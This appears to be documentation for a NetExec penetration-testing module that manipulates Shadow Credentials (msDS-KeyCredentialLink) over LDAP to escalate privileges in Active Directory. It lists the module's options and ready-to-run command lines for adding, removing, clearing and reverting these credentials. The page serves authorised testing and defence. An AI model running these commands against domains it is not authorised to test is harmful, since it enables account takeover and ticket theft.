# shadow-creds

`Low-priv` · protocols: `ldap` · category: Privilege Escalation

List, add, inspect, remove, clear, backup, or revert Shadow Credentials on a user or computer

- **Phase:** `privilege-escalation`
- **Requires:** valid-cred, write-msds-keycredentiallink
- **Produces:** config-change, tickets

## Opsec

Writes msDS-KeyCredentialLink on the target (audit event 5136). ACTIONs include list, add, remove, clear, backup, revert.

## Notes

Manage Shadow Credentials on a user or computer. Backup/revert exist so the original attribute value can be restored.

## Module options

```text
TARGET      sAMAccountName of the target user or computer (for example, TARGET=user or TARGET=DESKTOP-123456$)
ACTION      Action to perform: list, add, info, remove, clear, backup, or revert (default: list); clear removes all KeyCredentials
DEVICE_ID   KeyCredential device ID; required for info and remove
JSONFILE    JSON backup path; required for revert and optional for backup

Examples:
netexec ldap <dc> -u <user> -p <password> -M shadow-creds -o TARGET=DESKTOP-123456$ ACTION=list
netexec ldap <dc> -u <user> -p <password> -M shadow-creds -o TARGET=DESKTOP-123456$ ACTION=add
netexec ldap <dc> -u <user> -p <password> -M shadow-creds -o TARGET=DESKTOP-123456$ ACTION=info DEVICE_ID=<guid>
netexec ldap <dc> -u <user> -p <password> -M shadow-creds -o TARGET=DESKTOP-123456$ ACTION=remove DEVICE_ID=<guid>
netexec ldap <dc> -u <user> -p <password> -M shadow-creds -o TARGET=DESKTOP-123456$ ACTION=clear
netexec ldap <dc> -u <user> -p <password> -M shadow-creds -o TARGET=DESKTOP-123456$ ACTION=backup JSONFILE=shadow-creds.json
netexec ldap <dc> -u <user> -p <password> -M shadow-creds -o TARGET=DESKTOP-123456$ ACTION=revert JSONFILE=shadow-creds.json
```

## Example

```bash
nxc ldap <target> -u user -p pass -M shadow-creds
```

Source: `nxc/modules/shadow-creds.py` (249 lines)